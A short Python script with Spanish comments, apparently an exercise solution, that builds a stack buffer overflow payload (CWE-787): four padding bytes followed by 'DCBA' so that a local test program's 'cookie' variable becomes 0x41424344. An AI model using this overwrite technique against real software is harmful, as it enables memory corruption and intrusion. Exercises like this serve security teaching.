#!/usr/bin/env python3
"""
Payload para explotar CWE-787 (Out-of-bounds Write) en programa.out.

buf tiene 4 bytes y cookie (int, 4 bytes) queda justo despues en la pila.
Para que cookie valga 0x41424344 hay que escribir, en little-endian,
los bytes 0x44 0x43 0x42 0x41 (es decir, la cadena "DCBA").

Uso:
    python3 payload.py | ./programa.out
"""
import sys

relleno = b"A" * 4                       # llena por completo "buf"
valor_cookie = bytes([0x44, 0x43, 0x42, 0x41])  # "DCBA" -> cookie = 0x41424344

sys.stdout.buffer.write(relleno + valor_cookie + b"\n")
